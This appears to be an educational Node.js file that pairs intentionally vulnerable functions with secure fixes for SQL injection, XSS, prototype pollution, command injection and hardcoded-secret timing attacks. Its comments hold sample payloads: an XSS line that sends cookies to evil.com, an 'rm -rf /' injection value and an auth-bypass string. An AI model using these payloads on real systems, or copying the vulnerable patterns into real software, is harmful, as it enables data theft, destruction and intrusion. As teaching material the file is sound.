/**
 * ============================================================================
 * SECURITY VULNERABILITIES DEMO
 * ============================================================================
 * This file demonstrates common JavaScript/Node.js security vulnerabilities
 * alongside their secure alternatives. FOR EDUCATIONAL PURPOSES ONLY.
 *
 * Vulnerabilities covered:
 *   1. SQL Injection
 *   2. Cross-Site Scripting (XSS)
 *   3. Insecure Deserialization / Prototype Pollution
 *   4. Command Injection
 *   5. Broken Authentication (Hardcoded Secrets & Timing Attacks)
 * ============================================================================
 */

// ─────────────────────────────────────────────────────────────────────────────
// 1. SQL INJECTION
// ─────────────────────────────────────────────────────────────────────────────

/**
 * VULNERABLE: User input is concatenated directly into the SQL query.
 * An attacker can supply:  username = "admin' OR '1'='1' --"
 * This turns the query into:
 *   SELECT * FROM users WHERE username = 'admin' OR '1'='1' --' AND password = '...'
 * ...which bypasses authentication entirely.
 */
function vulnerableLogin(db, username, password) {
  const query = `SELECT * FROM users WHERE username = '${username}' AND password = '${password}'`;
  return db.execute(query); // ⚠️ NEVER do this
}

/**
 * SECURE: Use parameterized / prepared statements.
 * The database driver treats parameters as data, not executable SQL.
 */
function secureLogin(db, username, password) {
  const query = "SELECT * FROM users WHERE username = ? AND password = ?";
  return db.execute(query, [username, password]); // ✅ Safe
}


// ─────────────────────────────────────────────────────────────────────────────
// 2. CROSS-SITE SCRIPTING (XSS)
// ─────────────────────────────────────────────────────────────────────────────

/**
 * VULNERABLE: Inserting user-supplied content into HTML without escaping.
 * An attacker can submit a comment like:
 *   <img src=x onerror="fetch('https://evil.com/steal?c='+document.cookie)">
 * This executes arbitrary JavaScript in every visitor's browser.
 */
function vulnerableRenderComment(comment) {
  return `<div class="comment">${comment}</div>`; // ⚠️ Raw HTML injection
}

/**
 * SECURE: Escape all special HTML characters before rendering.
 */
function escapeHtml(str) {
  const map = { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#039;" };
  return str.replace(/[&<>"']/g, (ch) => map[ch]);
}

function secureRenderComment(comment) {
  return `<div class="comment">${escapeHtml(comment)}</div>`; // ✅ Safe
}


// ─────────────────────────────────────────────────────────────────────────────
// 3. PROTOTYPE POLLUTION
// ─────────────────────────────────────────────────────────────────────────────

/**
 * VULNERABLE: Recursively merging objects without checking for dangerous keys.
 * An attacker sends JSON like:  { "__proto__": { "isAdmin": true } }
 * After the merge, EVERY object in the application now has isAdmin === true.
 */
function vulnerableMerge(target, source) {
  for (const key in source) {
    if (typeof source[key] === "object" && source[key] !== null) {
      if (!target[key]) target[key] = {};
      vulnerableMerge(target[key], source[key]); // ⚠️ Pollutes Object.prototype
    } else {
      target[key] = source[key];
    }
  }
  return target;
}

// Demonstration of the attack:
function demoPollution() {
  const maliciousPayload = JSON.parse('{"__proto__": {"isAdmin": true}}');
  const config = {};
  vulnerableMerge(config, maliciousPayload);

  const innocentObject = {};
  console.log("innocentObject.isAdmin:", innocentObject.isAdmin); // true  ⚠️
}

/**
 * SECURE: Block prototype-related keys during merge.
 */
function secureMerge(target, source) {
  const DANGEROUS_KEYS = new Set(["__proto__", "constructor", "prototype"]);

  for (const key in source) {
    if (DANGEROUS_KEYS.has(key)) continue; // ✅ Skip dangerous keys
    if (!Object.prototype.hasOwnProperty.call(source, key)) continue;

    if (typeof source[key] === "object" && source[key] !== null) {
      if (!target[key]) target[key] = {};
      secureMerge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}


// ─────────────────────────────────────────────────────────────────────────────
// 4. COMMAND INJECTION
// ─────────────────────────────────────────────────────────────────────────────

const { execSync, execFileSync } = require("child_process");

/**
 * VULNERABLE: Interpolating user input into a shell command.
 * An attacker supplies:  filename = "file.txt; rm -rf /"
 * The shell interprets the semicolon and runs both commands.
 */
function vulnerableFileInfo(filename) {
  return execSync(`file ${filename}`).toString(); // ⚠️ Shell injection
}

/**
 * SECURE: Use execFileSync which does NOT invoke a shell.
 * Arguments are passed as an array, so metacharacters are harmless.
 */
function secureFileInfo(filename) {
  return execFileSync("file", [filename]).toString(); // ✅ No shell interpretation
}


// ─────────────────────────────────────────────────────────────────────────────
// 5. BROKEN AUTHENTICATION — HARDCODED SECRETS & TIMING ATTACKS
// ─────────────────────────────────────────────────────────────────────────────

const crypto = require("crypto");

/**
 * VULNERABLE:
 *  - API key is hardcoded in source (will leak via version control).
 *  - Simple === comparison is susceptible to timing attacks: an attacker
 *    can measure response times to guess the key one character at a time.
 */
function vulnerableAuth(request) {
  const SECRET_API_KEY = "sk-super-secret-key-12345"; // ⚠️ Hardcoded secret
  return request.headers["x-api-key"] === SECRET_API_KEY; // ⚠️ Timing attack
}

/**
 * SECURE:
 *  - Read the secret from an environment variable.
 *  - Use crypto.timingSafeEqual for constant-time comparison.
 */
function secureAuth(request) {
  const secretKey = process.env.API_SECRET_KEY; // ✅ From environment
  if (!secretKey) throw new Error("API_SECRET_KEY not configured");

  const provided = Buffer.from(request.headers["x-api-key"] || "");
  const expected = Buffer.from(secretKey);

  if (provided.length !== expected.length) return false;
  return crypto.timingSafeEqual(provided, expected); // ✅ Constant-time comparison
}


// ─────────────────────────────────────────────────────────────────────────────
// SUMMARY TABLE
// ─────────────────────────────────────────────────────────────────────────────
console.log(`
┌────┬──────────────────────────┬──────────────────────────────────────────┐
│  # │ Vulnerability            │ Mitigation                               │
├────┼──────────────────────────┼──────────────────────────────────────────┤
│  1 │ SQL Injection            │ Parameterized queries / prepared stmts   │
│  2 │ Cross-Site Scripting     │ Escape/sanitize all user output          │
│  3 │ Prototype Pollution      │ Block __proto__, constructor, prototype  │
│  4 │ Command Injection        │ execFileSync with argument arrays        │
│  5 │ Broken Authentication    │ Env vars + constant-time comparison      │
└────┴──────────────────────────┴──────────────────────────────────────────┘
`);
